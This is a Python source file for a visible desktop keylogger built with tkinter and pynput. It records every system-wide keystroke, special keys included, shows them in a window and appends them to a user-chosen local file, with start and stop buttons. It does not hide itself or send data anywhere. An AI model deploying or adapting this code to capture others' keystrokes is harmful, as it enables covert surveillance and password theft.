import tkinter as tk
from tkinter import messagebox, filedialog
from pynput.keyboard import Listener
import threading
import os
import subprocess
import platform

class KeyloggerGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("Pro Keylogger GUI with File Location Selection")
        self.root.geometry("550x450")

        # Default log file path
        self.log_file_path = os.path.abspath("keylog.txt")

        # Log File Path Label
        self.path_label = tk.Label(root, text=f"Log File Saved At:\n{self.log_file_path}", fg="blue")
        self.path_label.pack(pady=5)

        # Text Area
        self.log_text = tk.Text(root, height=15, width=70)
        self.log_text.pack(pady=10)

        # ---- Buttons Row 1 ----
        frame1 = tk.Frame(root)
        frame1.pack(pady=5)

        self.start_button = tk.Button(frame1, text="Start Logging", command=self.start_logging)
        self.start_button.pack(side=tk.LEFT, padx=5)

        self.stop_button = tk.Button(frame1, text="Stop Logging", command=self.stop_logging, state=tk.DISABLED)
        self.stop_button.pack(side=tk.LEFT, padx=5)

        self.open_file_button = tk.Button(frame1, text="Open Log File", command=self.open_log_file)
        self.open_file_button.pack(side=tk.LEFT, padx=5)

        # ---- Buttons Row 2 ----
        frame2 = tk.Frame(root)
        frame2.pack(pady=5)


        self.choose_path_button = tk.Button(frame2, text="Choose Save Location", command=self.choose_save_location)
        self.choose_path_button.pack(side=tk.LEFT, padx=5)

        # Flags & Threads
        self.is_logging = False
        self.listener = None
        self.logging_thread = None
        self.log_buffer = []

    # ---------------------- CHOOSE FILE LOCATION ----------------------

    def choose_save_location(self):
        save_path = filedialog.asksaveasfilename(
            title="Select Log File Save Location",
            defaultextension=".txt",
            filetypes=[("Text Files", "*.txt"), ("All Files", "*.*")]
        )

        if save_path:
            self.log_file_path = save_path
            self.path_label.config(text=f"Log File Saved At:\n{self.log_file_path}")
            messagebox.showinfo("Success", f"Log file location set to:\n{self.log_file_path}")

    # ---------------------- KEYLOGGER ----------------------

    def on_press(self, key):
        try:
            char = key.char
        except AttributeError:
            special_keys = {
                key.space: " ",
                key.enter: "\n",
                key.backspace: "[BACKSPACE]",
                key.shift: "[SHIFT]",
                key.ctrl: "[CTRL]",
                key.alt: "[ALT]",
                key.tab: "[TAB]"
            }
            char = special_keys.get(key, f"[{key}]")

        self.log_buffer.append(char)
        self.root.after(0, self.update_gui)

        # Write keystroke to chosen file
        with open(self.log_file_path, "a") as f:
            f.write(char)

    def update_gui(self):
        for char in self.log_buffer:
            self.log_text.insert(tk.END, char)
        self.log_buffer.clear()
        self.log_text.see(tk.END)

    # ---------------------- LISTENER THREAD ----------------------

    def run_listener(self):
        with Listener(on_press=self.on_press) as listener:
            self.listener = listener
            listener.join()

    def start_logging(self):
        if not self.is_logging:
            self.is_logging = True
            self.start_button.config(state=tk.DISABLED)
            self.stop_button.config(state=tk.NORMAL)

            self.logging_thread = threading.Thread(target=self.run_listener, daemon=True)
            self.logging_thread.start()

    def stop_logging(self):
        if self.is_logging:
            self.is_logging = False
            if self.listener:
                self.listener.stop()

            self.start_button.config(state=tk.NORMAL)
            self.stop_button.config(state=tk.DISABLED)

  

    # ---------------------- OPEN FILE ----------------------

    def open_log_file(self):
        if not os.path.exists(self.log_file_path):
            open(self.log_file_path, "w").close()

        system = platform.system()

        if system == "Windows":
            os.startfile(self.log_file_path)
        elif system == "Darwin":
            subprocess.call(["open", self.log_file_path])
        else:
            subprocess.call(["xdg-open", self.log_file_path])


# ---------------------- RUN APP ----------------------
if __name__ == "__main__":
    root = tk.Tk()
    app = KeyloggerGUI(root)
    root.mainloop()
